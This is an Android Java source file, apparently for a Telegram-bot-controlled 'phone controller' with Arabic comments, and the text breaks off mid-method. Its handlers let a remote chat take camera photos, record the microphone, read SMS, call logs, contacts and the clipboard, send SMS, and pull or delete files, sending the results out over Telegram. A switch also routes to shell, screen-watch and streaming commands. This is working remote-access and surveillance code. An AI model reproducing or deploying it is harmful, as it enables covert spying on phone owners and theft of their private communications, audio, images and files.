package com.example.phonecontroller;

import android.app.ActivityManager;
import android.content.*;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.ImageFormat;
import android.hardware.camera2.*;
import android.location.Location;
import android.location.LocationManager;
import android.media.*;
import android.net.Uri;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.os.*;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.speech.tts.TextToSpeech;
import android.telephony.SmsManager;
import android.util.Log;

import androidx.annotation.NonNull;
import org.json.JSONArray;
import org.json.JSONObject;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.ByteBuffer;
import java.util.*;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

public class PhoneCommands {
    private static final String TAG = "PhoneCommands";
    private final Context context;
    private final TelegramAPI api;
    private final SecurityGuardian guardian;
    private MediaPlayer alarmPlayer;
    private MediaRecorder mediaRecorder;
    private String currentRecordingPath;
    private volatile boolean sosRunning = false;
    private LiveStreamServer streamServer;

    public PhoneCommands(Context context, TelegramAPI api, SecurityGuardian guardian) {
        this.context = context;
        this.api = api;
        this.guardian = guardian;
        this.streamServer = new LiveStreamServer(context);
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  تنفيذ الأوامر                                       ║
    // ╚══════════════════════════════════════════════════════╝
    public void handleCommand(long chatId, String command, String args) {
        switch (command) {
            case "/start": case "/help": cmdHelp(chatId); break;
            case "/battery": cmdBattery(chatId); break;
            case "/location": cmdLocation(chatId); break;
            case "/alarm": cmdAlarm(chatId); break;
            case "/stopalarm": cmdStopAlarm(chatId); break;
            case "/vibrate": cmdVibrate(chatId); break;
            case "/torch": cmdTorch(chatId, args); break;
            case "/photo": cmdPhoto(chatId, args); break;
            case "/video": cmdVideo(chatId, args); break;
            case "/record": cmdRecord(chatId, args); break;
            case "/volume": cmdVolume(chatId, args); break;
            case "/brightness": cmdBrightness(chatId, args); break;
            case "/readsms": cmdReadSms(chatId); break;
            case "/sms": cmdSendSms(chatId, args); break;
            case "/calls": cmdCallLog(chatId); break;
            case "/contacts": cmdContacts(chatId, args); break;
            case "/ls": cmdListFiles(chatId, args); break;
            case "/pull": cmdPullFile(chatId, args); break;
            case "/delfile": cmdDeleteFile(chatId, args); break;
            case "/apps": cmdApps(chatId); break;
            case "/info": cmdInfo(chatId); break;
            case "/wifi": cmdWifi(chatId); break;
            case "/ip": cmdIp(chatId); break;
            case "/getclip": cmdGetClip(chatId); break;
            case "/copy": cmdSetClip(chatId, args); break;
            case "/say": cmdSpeak(chatId, args); break;
            case "/notifs": cmdNotifs(chatId, args); break;
            case "/bluetooth": cmdBluetooth(chatId, args); break;
            case "/ringer": cmdRingerMode(chatId, args); break;
            case "/openurl": cmdOpenUrl(chatId, args); break;
            case "/panel": cmdPanel(chatId, args); break;
            case "/intruder": cmdIntruder(chatId); break;
            case "/findmyphone": cmdFindMyPhone(chatId); break;
            case "/flashsos": cmdFlashSos(chatId, args); break;
            case "/shell": cmdShell(chatId, args); break;
            case "/dial": cmdDial(chatId, args); break;
            case "/sensors": cmdSensors(chatId); break;
            case "/storage": cmdStorage(chatId); break;
            case "/searchfile": cmdSearchFile(chatId, args); break;
            case "/launch": cmdLaunchApp(chatId, args); break;
            case "/watch": cmdWatchScreen(chatId, args); break;
            case "/upload": cmdCloudUpload(chatId, args); break;
            case "/stream": cmdStartStream(chatId, args); break;
            case "/stopstream": cmdStopStream(chatId); break;
            default: api.sendMessage(chatId, "❓ أمر غير معروف. أرسل /help أو /panel"); break;
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  القائمة الرئيسية                                     ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdHelp(long chatId) {
        String msg = "👑 لوحة التحكم الشاملة بهاتف أندرويد\n" +
            "🎛 أرسل /panel لعرض أزرار التحكم السريعة!\n\n" +
            "📍 الموقع والبحث عن الهاتف:\n" +
            "/location - تحديد موقع GPS\n" +
            "/alarm - تشغيل إنذار بأقصى صوت\n" +
            "/stopalarm - إيقاف الإنذار\n" +
            "/vibrate - هز الهاتف\n\n" +
            "📸 الكاميرا والتسجيل:\n" +
            "/photo - صورة بالكاميرا الخلفية\n" +
            "/photo front - صورة بالأمامية\n" +
            "/video [front] [المدة] - تسجيل فيديو بالصوت\n" +
            "/record [المدة] - تسجيل صوتي (افتراضي 10ث)\n\n" +
            "🗣 التفاعل والصوت:\n" +
            "/say <نص> - نطق نص عبر سماعة الهاتف (TTS)\n" +
            "/ringer normal|vibrate|silent - وضع الرنين\n" +
            "/openurl <رابط> - فتح رابط في متصفح الهاتف\n\n" +
            "🔔 الإشعارات:\n" +
            "/notifs - قراءة آخر إشعارات التطبيقات\n" +
            "/notifs clear - مسح سجل الإشعارات\n\n" +
            "🔋 النظام:\n" +
            "/battery - تقرير البطارية\n" +
            "/info - مواصفات الهاتف\n" +
            "/torch on | off - الكشاف\n" +
            "/volume 80 - مستوى الصوت\n" +
            "/brightness 70 - سطوع الشاشة\n\n" +
            "📶 الشبكة والبلوتوث:\n" +
            "/wifi - معلومات الواي فاي\n" +
            "/ip - IP العام\n" +
            "/bluetooth - حالة البلوتوث والأجهزة المقترنة\n\n" +
            "💬 الرسائل والمكالمات:\n" +
            "/readsms - آخر 5 رسائل واردة\n" +
            "/sms 01012345678 نص - إرسال SMS\n" +
            "/calls - سجل آخر 10 مكالمات\n\n" +
            "📇 جهات الاتصال:\n" +
            "/contacts - عرض الأرقام\n" +
            "/contacts أحمد - بحث\n\n" +
            "📁 الملفات:\n" +
            "/ls - تصفح الذاكرة\n" +
            "/pull مسار/ملف - سحب ملف\n" +
            "/delfile مسار/ملف - حذف ملف\n\n" +
            "📱 التطبيقات:\n" +
            "/apps - التطبيقات المثبتة\n\n" +
            "📋 الحافظة:\n" +
            "/getclip - قراءة المنسوخ\n" +
            "/copy نص - نسخ نص\n\n" +
            "ℹ️ /help - عرض هذه القائمة";
        api.sendMessage(chatId, msg);
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  1. البطارية                                         ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdBattery(long chatId) {
        try {
            IntentFilter ifilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent bi = context.registerReceiver(null, ifilter);
            if (bi == null) { api.sendMessage(chatId, "❌ تعذر قراءة البطارية"); return; }

            int level = bi.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
            int scale = bi.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
            int pct = (int)(level * 100.0 / scale);
            int status = bi.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
            boolean charging = status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL;
            int plugged = bi.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1);
            float temp = bi.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) / 10.0f;
            float voltage = bi.getIntExtra(BatteryManager.EXTRA_VOLTAGE, 0) / 1000.0f;
            int health = bi.getIntExtra(BatteryManager.EXTRA_HEALTH, -1);

            String plugStr;
            if (plugged == BatteryManager.BATTERY_PLUGGED_USB) plugStr = "🔌 USB";
            else if (plugged == BatteryManager.BATTERY_PLUGGED_AC) plugStr = "⚡ شاحن جداري";
            else if (plugged == BatteryManager.BATTERY_PLUGGED_WIRELESS) plugStr = "📡 لاسلكي";
            else plugStr = "غير متصل";

            String healthStr = (health == BatteryManager.BATTERY_HEALTH_GOOD) ? "جيدة ✅" : "تحتاج فحص ⚠️";
            String stateStr = charging ? "جاري الشحن عبر " + plugStr : "🔋 يعمل على البطارية";

            String msg = "🔋 تقرير البطارية:\n" +
                "• النسبة: " + pct + "%\n" +
                "• الحالة: " + stateStr + "\n" +
                "• الحرارة: " + temp + "°C\n" +
                "• الجهد: " + voltage + "V\n" +
                "• الصحة: " + healthStr;
            api.sendMessage(chatId, msg);
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  2. الموقع GPS                                       ║
    // ╚══════════════════════════════════════════════════════╝
    @SuppressWarnings("MissingPermission")
    private void cmdLocation(long chatId) {
        api.sendMessage(chatId, "🛰 جاري تحديد الموقع...");
        try {
            LocationManager lm = (LocationManager) context.getSystemService(Context.LOCATION_SERVICE);
            String[] providers = {LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER, LocationManager.PASSIVE_PROVIDER};
            Location best = null;
            for (String p : providers) {
                try {
                    Location loc = lm.getLastKnownLocation(p);
                    if (loc != null && (best == null || loc.getTime() > best.getTime())) best = loc;
                } catch (Exception ignored) {}
            }

            if (best != null) {
                double lat = best.getLatitude(), lon = best.getLongitude();
                float acc = best.getAccuracy();
                api.sendLocation(chatId, lat, lon);
                api.sendMessage(chatId, "📍 موقع الهاتف:\n• الإحداثيات: " + lat + ", " + lon +
                    "\n• الدقة: ~" + (int)acc + " متر\n• الخريطة: https://www.google.com/maps?q=" + lat + "," + lon);
            } else {
                api.sendMessage(chatId, "⚠️ تعذر جلب الموقع. تأكد من تفعيل GPS.");
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  3. الإنذار والاهتزاز                                ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdAlarm(long chatId) {
        try {
            cmdStopAlarmInternal();
            AudioManager am = (AudioManager) context.getSystemService(Context.AUDIO_SERVICE);
            am.setStreamVolume(AudioManager.STREAM_ALARM, am.getStreamMaxVolume(AudioManager.STREAM_ALARM), 0);

            Uri alertUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM);
            if (alertUri == null) alertUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE);

            alarmPlayer = new MediaPlayer();
            alarmPlayer.setDataSource(context, alertUri);
            alarmPlayer.setAudioAttributes(new AudioAttributes.Builder()
                .setUsage(AudioAttributes.USAGE_ALARM)
                .setContentType(AudioAttributes.CONTENT_TYPE_SONIFICATION).build());
            alarmPlayer.setLooping(true);
            alarmPlayer.prepare();
            alarmPlayer.start();
            api.sendMessage(chatId, "🚨 الإنذار يعمل بأقصى صوت!\nلإيقافه: /stopalarm");
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    private void cmdStopAlarm(long chatId) {
        cmdStopAlarmInternal();
        api.sendMessage(chatId, "🔇 تم إيقاف الإنذار.");
    }

    private void cmdStopAlarmInternal() {
        try {
            if (alarmPlayer != null) {
                if (alarmPlayer.isPlaying()) alarmPlayer.stop();
                alarmPlayer.release();
                alarmPlayer = null;
            }
        } catch (Exception ignored) {}
    }

    private void cmdVibrate(long chatId) {
        try {
            Vibrator v = (Vibrator) context.getSystemService(Context.VIBRATOR_SERVICE);
            if (v != null && v.hasVibrator()) {
                v.vibrate(3000);
                api.sendMessage(chatId, "📳 تم هز الهاتف.");
            } else {
                api.sendMessage(chatId, "⚠️ لا يدعم الاهتزاز.");
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  4. الكشاف                                           ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdTorch(long chatId, String args) {
        try {
            CameraManager cm = (CameraManager) context.getSystemService(Context.CAMERA_SERVICE);
            String camId = cm.getCameraIdList()[0];
            boolean on = args == null || args.isEmpty() || args.equalsIgnoreCase("on") || args.equals("تشغيل");
            cm.setTorchMode(camId, on);
            api.sendMessage(chatId, "🔦 الكشاف: " + (on ? "مضاء" : "مطفأ"));
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  5. التقاط صورة بالكاميرا                             ║
    // ╚══════════════════════════════════════════════════════╝
    @SuppressWarnings("MissingPermission")
    private void cmdPhoto(long chatId, String args) {
        api.sendMessage(chatId, "📸 جاري التقاط صورة...");
        try {
            boolean front = args != null && (args.equalsIgnoreCase("front") || args.contains("أمامية") || args.contains("selfie"));
            int facing = front ? CameraCharacteristics.LENS_FACING_FRONT : CameraCharacteristics.LENS_FACING_BACK;

            CameraManager cm = (CameraManager) context.getSystemService(Context.CAMERA_SERVICE);
            String cameraId = null;
            for (String id : cm.getCameraIdList()) {
                CameraCharacteristics chars = cm.getCameraCharacteristics(id);
                Integer f = chars.get(CameraCharacteristics.LENS_FACING);
                if (f != null && f == facing) { cameraId = id; break; }
            }
            if (cameraId == null) cameraId = cm.getCameraIdList()[0];

            HandlerThread ht = new HandlerThread("CamBg");
            ht.start();
            Handler handler = new Handler(ht.getLooper());

            final String[] resultPath = {null};
            final CountDownLatch latch = new CountDownLatch(1);

            ImageReader reader = ImageReader.newInstance(1280, 720, ImageFormat.JPEG, 1);
            reader.setOnImageAvailableListener(r -> {
                Image image = null;
                try {
                    image = r.acquireLatestImage();
                    if (image != null) {
                        ByteBuffer buf = image.getPlanes()[0].getBuffer();
                        byte[] bytes = new byte[buf.remaining()];
                        buf.get(bytes);
                        File dir = new File(context.getFilesDir(), "captures");
                        dir.mkdirs();
                        File file = new File(dir, "photo_" + System.currentTimeMillis() + ".jpg");
                        FileOutputStream fos = new FileOutputStream(file);
                        fos.write(bytes);
                        fos.close();
                        resultPath[0] = file.getAbsolutePath();
                    }
                } catch (Exception e) { Log.e(TAG, "capture err", e); }
                finally { if (image != null) image.close(); latch.countDown(); }
            }, handler);

            final String fCamId = cameraId;
            cm.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override public void onOpened(@NonNull CameraDevice camera) {
                    try {
                        CaptureRequest.Builder b = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                        b.addTarget(reader.getSurface());
                        b.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO);
                        camera.createCaptureSession(Arrays.asList(reader.getSurface()),
                            new CameraCaptureSession.StateCallback() {
                                @Override public void onConfigured(@NonNull CameraCaptureSession session) {
                                    try {
                                        session.capture(b.build(), new CameraCaptureSession.CaptureCallback() {
                                            @Override public void onCaptureCompleted(@NonNull CameraCaptureSession s, @NonNull CaptureRequest r, @NonNull TotalCaptureResult res) { camera.close(); }
                                        }, handler);
                                    } catch (Exception e) { latch.countDown(); }
                                }
                                @Override public void onConfigureFailed(@NonNull CameraCaptureSession s) { camera.close(); latch.countDown(); }
                            }, handler);
                    } catch (Exception e) { camera.close(); latch.countDown(); }
                }
                @Override public void onDisconnected(@NonNull CameraDevice c) { c.close(); latch.countDown(); }
                @Override public void onError(@NonNull CameraDevice c, int err) { c.close(); latch.countDown(); }
            }, handler);

            latch.await(10, TimeUnit.SECONDS);
            ht.quitSafely();

            if (resultPath[0] != null) {
                File f = new File(resultPath[0]);
                String cam = front ? "الأمامية 🤳" : "الخلفية 📷";
                api.sendPhoto(chatId, f, "📸 صورة من الكاميرا " + cam);
                f.delete();
            } else {
                api.sendMessage(chatId, "⚠️ فشل التقاط الصورة.");
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  6. تسجيل الصوت                                      ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdRecord(long chatId, String args) {
        int duration = 10;
        if (args != null && !args.isEmpty()) {
            try { duration = Math.min(Math.max(Integer.parseInt(args.trim()), 5), 60); } catch (Exception ignored) {}
        }
        api.sendMessage(chatId, "🎙 جاري التسجيل لمدة " + duration + " ثانية...");
        try {
            stopRecordingInternal();
            File dir = new File(context.getFilesDir(), "recordings");
            dir.mkdirs();
            currentRecordingPath = new File(dir, "rec_" + System.currentTimeMillis() + ".3gp").getAbsolutePath();

            mediaRecorder = new MediaRecorder();
            mediaRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            mediaRecorder.setOutputFile(currentRecordingPath);
            mediaRecorder.prepare();
            mediaRecorder.start();

            Thread.sleep(duration * 1000L + 500);
            stopRecordingInternal();

            File recFile = new File(currentRecordingPath);
            if (recFile.exists() && recFile.length() > 0) {
                api.sendAudio(chatId, recFile, "🎙 تسجيل صوتي (" + duration + " ثانية)");
                recFile.delete();
            } else {
                api.sendMessage(chatId, "⚠️ فشل التسجيل.");
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    private void stopRecordingInternal() {
        try { if (mediaRecorder != null) { mediaRecorder.stop(); mediaRecorder.release(); mediaRecorder = null; } } catch (Exception ignored) {}
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  7. الصوت والسطوع                                    ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdVolume(long chatId, String args) {
        if (args == null || args.isEmpty()) { api.sendMessage(chatId, "❌ استخدم: /volume 80"); return; }
        try {
            int pct = Math.min(Math.max(Integer.parseInt(args.trim()), 0), 100);
            AudioManager am = (AudioManager) context.getSystemService(Context.AUDIO_SERVICE);
            int maxVol = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
            int vol = (int)(maxVol * pct / 100.0);
            am.setStreamVolume(AudioManager.STREAM_MUSIC, vol, 0);
            am.setStreamVolume(AudioManager.STREAM_RING, vol, 0);
            api.sendMessage(chatId, "🔊 الصوت: " + pct + "%");
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    private void cmdBrightness(long chatId, String args) {
        if (args == null || args.isEmpty()) { api.sendMessage(chatId, "❌ استخدم: /brightness 70"); return; }
        try {
            int pct = Math.min(Math.max(Integer.parseInt(args.trim()), 0), 100);
            int brightness = (int)(255 * pct / 100.0);
            ContentResolver cr = context.getContentResolver();
            Settings.System.putInt(cr, Settings.System.SCREEN_BRIGHTNESS_MODE, 0);
            Settings.System.putInt(cr, Settings.System.SCREEN_BRIGHTNESS, brightness);
            api.sendMessage(chatId, "🔆 السطوع: " + pct + "%");
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  8. الرسائل SMS                                      ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdReadSms(long chatId) {
        try {
            Cursor cursor = context.getContentResolver().query(
                Uri.parse("content://sms/inbox"), null, null, null, "date DESC LIMIT 5");
            if (cursor != null && cursor.moveToFirst()) {
                StringBuilder sb = new StringBuilder("📩 آخر الرسائل الواردة:\n\n");
                int idxA = cursor.getColumnIndex("address");
                int idxB = cursor.getColumnIndex("body");
                int n = 1;
                do {
                    sb.append(n).append(". 👤 ").append(cursor.getString(idxA))
                      .append("\n💬 ").append(cursor.getString(idxB)).append("\n───────\n");
                    n++;
                } while (cursor.moveToNext() && n <= 5);
                cursor.close();
                api.sendMessage(chatId, sb.toString());
            } else {
                api.sendMessage(chatId, "ℹ️ لا توجد رسائل واردة.");
            }
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    private void cmdSendSms(long chatId, String args) {
        if (args == null || !args.contains(" ")) {
            api.sendMessage(chatId, "❌ استخدم: /sms 01012345678 نص الرسالة");
            return;
        }
        try {
            String[] parts = args.split(" ", 2);
            SmsManager.getDefault().sendTextMessage(parts[0], null, parts[1], null, null);
            api.sendMessage(chatId, "📨 تم إرسال SMS إلى " + parts[0]);
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║  9. سجل المكالمات                                    ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdCallLog(long chatId) {
        try {
            Cursor cursor = context.getContentResolver().query(
                CallLog.Calls.CONTENT_URI, null, null, null, CallLog.Calls.DATE + " DESC LIMIT 10");
            if (cursor != null && cursor.moveToFirst()) {
                StringBuilder sb = new StringBuilder("📞 سجل المكالمات (آخر 10):\n\n");
                int idxN = cursor.getColumnIndex(CallLog.Calls.NUMBER);
                int idxT = cursor.getColumnIndex(CallLog.Calls.TYPE);
                int idxNm = cursor.getColumnIndex(CallLog.Calls.CACHED_NAME);
                int idxD = cursor.getColumnIndex(CallLog.Calls.DURATION);
                int n = 1;
                do {
                    String num = cursor.getString(idxN);
                    String name = cursor.getString(idxNm);
                    if (name == null) name = "غير مسجل";
                    int type = cursor.getInt(idxT);
                    int dur = cursor.getInt(idxD);
                    String ts = type == CallLog.Calls.OUTGOING_TYPE ? "صادرة ⬆️" :
                                type == CallLog.Calls.INCOMING_TYPE ? "واردة ⬇️" : "فائتة ❌";
                    sb.append(n).append(". ").append(ts).append(" | ").append(name)
                      .append(" (").append(num).append(") | ").append(dur).append("ث\n");
                    n++;
                } while (cursor.moveToNext() && n <= 10);
                cursor.close();
                api.sendMessage(chatId, sb.toString());
            } else {
                api.sendMessage(chatId, "ℹ️ السجل فارغ.");
            }
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 10. جهات الاتصال                                     ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdContacts(long chatId, String args) {
        try {
            String selection = null;
            String[] selArgs = null;
            if (args != null && !args.isEmpty()) {
                selection = ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " LIKE ?";
                selArgs = new String[]{"%" + args + "%"};
            }
            Cursor cursor = context.getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER},
                selection, selArgs, ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC LIMIT 20");

            if (cursor != null && cursor.moveToFirst()) {
                String title = (args != null && !args.isEmpty()) ? "🔍 نتائج البحث عن: " + args : "📇 جهات الاتصال (أول 20)";
                StringBuilder sb = new StringBuilder(title + "\n\n");
                int n = 1;
                do {
                    sb.append(n).append(". 👤 ").append(cursor.getString(0))
                      .append(": ").append(cursor.getString(1)).append("\n");
                    n++;
                } while (cursor.moveToNext());
                cursor.close();
                api.sendMessage(chatId, sb.toString());
            } else {
                api.sendMessage(chatId, "ℹ️ لم يتم العثور على جهات اتصال.");
            }
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 11. إدارة الملفات                                    ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdListFiles(long chatId, String args) {
        try {
            String path = (args != null && !args.isEmpty()) ? args : Environment.getExternalStorageDirectory().getAbsolutePath();
            File dir = new File(path);
            if (!dir.exists()) { api.sendMessage(chatId, "❌ المسار غير موجود: " + path); return; }

            File[] items = dir.listFiles();
            if (items == null) { api.sendMessage(chatId, "❌ لا يمكن قراءة المجلد."); return; }
            Arrays.sort(items);

            StringBuilder sb = new StringBuilder("📁 " + path + "\n\n");
            int count = 0;
            for (File item : items) {
                if (count >= 50) break;
                if (item.isDirectory()) {
                    sb.append("📁 ").append(item.getName()).append("/\n");
                } else {
                    long size = item.length();
                    String s = size > 1048576 ? String.format("%.1f MB", size / 1048576.0) :
                               size > 1024 ? String.format("%.1f KB", size / 1024.0) : size + " B";
                    sb.append("📄 ").append(item.getName()).append(" (").append(s).append(")\n");
                }
                count++;
            }
            if (items.length > 50) sb.append("\n... و ").append(items.length - 50).append(" عنصر آخر");
            api.sendMessage(chatId, sb.toString());
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    private void cmdPullFile(long chatId, String args) {
        if (args == null || args.isEmpty()) { api.sendMessage(chatId, "❌ استخدم: /pull مسار/الملف"); return; }
        try {
            File f = new File(args.trim());
            if (!f.isFile()) { api.sendMessage(chatId, "❌ الملف غير موجود: " + args); return; }
            if (f.length() > 20 * 1048576) {
                api.sendMessage(chatId, "☁️ الملف أكبر من 20 ميجا (" + String.format("%.1f MB", f.length() / 1048576.0) + ")، جاري رفعه للسحابة...");
                String link = CloudUploader.uploadFile(f);
                if (link != null) {
                    api.sendMessage(chatId, "✅ تم الرفع بنجاح!\n🔗 رابط التحميل المباشر:\n" + link);
                } else {
                    api.sendMessage(chatId, "❌ فشل الرفع السحابي.");
                }
                return;
            }
            api.sendDocument(chatId, f, "📄 " + f.getName());
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    private void cmdDeleteFile(long chatId, String args) {
        if (args == null || args.isEmpty()) { api.sendMessage(chatId, "❌ استخدم: /delfile مسار/الملف"); return; }
        try {
            File f = new File(args.trim());
            if (f.isFile()) { f.delete(); api.sendMessage(chatId, "✅ تم حذف: " + args); }
            else api.sendMessage(chatId, "❌ الملف غير موجود: " + args);
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 12. التطبيقات المثبتة                                ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdApps(long chatId) {
        try {
            PackageManager pm = context.getPackageManager();
            List<ApplicationInfo> apps = pm.getInstalledApplications(PackageManager.GET_META_DATA);
            List<String> userApps = new ArrayList<>();
            for (ApplicationInfo app : apps) {
                if ((app.flags & ApplicationInfo.FLAG_SYSTEM) == 0) {
                    userApps.add(pm.getApplicationLabel(app) + "\n   " + app.packageName);
                }
            }
            Collections.sort(userApps);
            StringBuilder sb = new StringBuilder("📱 التطبيقات المثبتة (" + userApps.size() + "):\n\n");
            for (int i = 0; i < Math.min(userApps.size(), 40); i++) {
                sb.append(i + 1).append(". ").append(userApps.get(i)).append("\n");
            }
            if (userApps.size() > 40) sb.append("\n... و ").append(userApps.size() - 40).append(" تطبيق آخر");
            api.sendMessage(chatId, sb.toString());
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 13. معلومات النظام والشبكة                            ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdInfo(long chatId) {
        try {
            StatFs stat = new StatFs(Environment.getExternalStorageDirectory().getPath());
            double totalGb = (stat.getBlockSizeLong() * stat.getBlockCountLong()) / (1024.0 * 1024 * 1024);
            double freeGb = (stat.getBlockSizeLong() * stat.getAvailableBlocksLong()) / (1024.0 * 1024 * 1024);

            ActivityManager am = (ActivityManager) context.getSystemService(Context.ACTIVITY_SERVICE);
            ActivityManager.MemoryInfo mi = new ActivityManager.MemoryInfo();
            am.getMemoryInfo(mi);
            double totalRam = mi.totalMem / (1024.0 * 1024 * 1024);
            double availRam = mi.availMem / (1024.0 * 1024 * 1024);

            String msg = "📲 مواصفات الهاتف:\n" +
                "• الشركة: " + Build.MANUFACTURER + "\n" +
                "• الموديل: " + Build.MODEL + "\n" +
                "• المعالج: " + Build.HARDWARE + "\n" +
                "• أندرويد: " + Build.VERSION.RELEASE + " (SDK " + Build.VERSION.SDK_INT + ")\n\n" +
                "💾 التخزين:\n" +
                "• الإجمالي: " + String.format("%.1f GB", totalGb) + "\n" +
                "• المتبقي: " + String.format("%.1f GB", freeGb) + "\n\n" +
                "🧠 الذاكرة (RAM):\n" +
                "• الإجمالي: " + String.format("%.1f GB", totalRam) + "\n" +
                "• المتاح: " + String.format("%.1f GB", availRam);
            api.sendMessage(chatId, msg);
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    private void cmdWifi(long chatId) {
        try {
            WifiManager wm = (WifiManager) context.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            WifiInfo ci = wm.getConnectionInfo();
            String ssid = ci.getSSID().replace("\"", "");
            int rssi = ci.getRssi();
            int speed = ci.getLinkSpeed();
            int ipInt = ci.getIpAddress();
            String ip = (ipInt & 0xFF) + "." + ((ipInt >> 8) & 0xFF) + "." + ((ipInt >> 16) & 0xFF) + "." + ((ipInt >> 24) & 0xFF);
            String signal = rssi > -50 ? "ممتازة 🟢" : rssi > -70 ? "جيدة 🟡" : "ضعيفة 🔴";

            String msg = "📶 معلومات الواي فاي:\n" +
                "• الشبكة: " + ssid + "\n" +
                "• IP المحلي: " + ip + "\n" +
                "• السرعة: " + speed + " Mbps\n" +
                "• الإشارة: " + rssi + " dBm (" + signal + ")";
            api.sendMessage(chatId, msg);
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    private void cmdIp(long chatId) {
        try {
            HttpURLConnection conn = (HttpURLConnection) new URL("https://api.ipify.org").openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(5000);
            BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            String ip = br.readLine();
            br.close();
            conn.disconnect();
            api.sendMessage(chatId, "🌐 IP العام: " + ip);
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 14. الحافظة                                          ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdGetClip(long chatId) {
        try {
            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    ClipboardManager cm = (ClipboardManager) context.getSystemService(Context.CLIPBOARD_SERVICE);
                    if (cm.hasPrimaryClip() && cm.getPrimaryClip().getItemCount() > 0) {
                        CharSequence text = cm.getPrimaryClip().getItemAt(0).getText();
                        if (text != null) {
                            api.sendMessage(chatId, "📋 الحافظة:\n" + text.toString());
                            return;
                        }
                    }
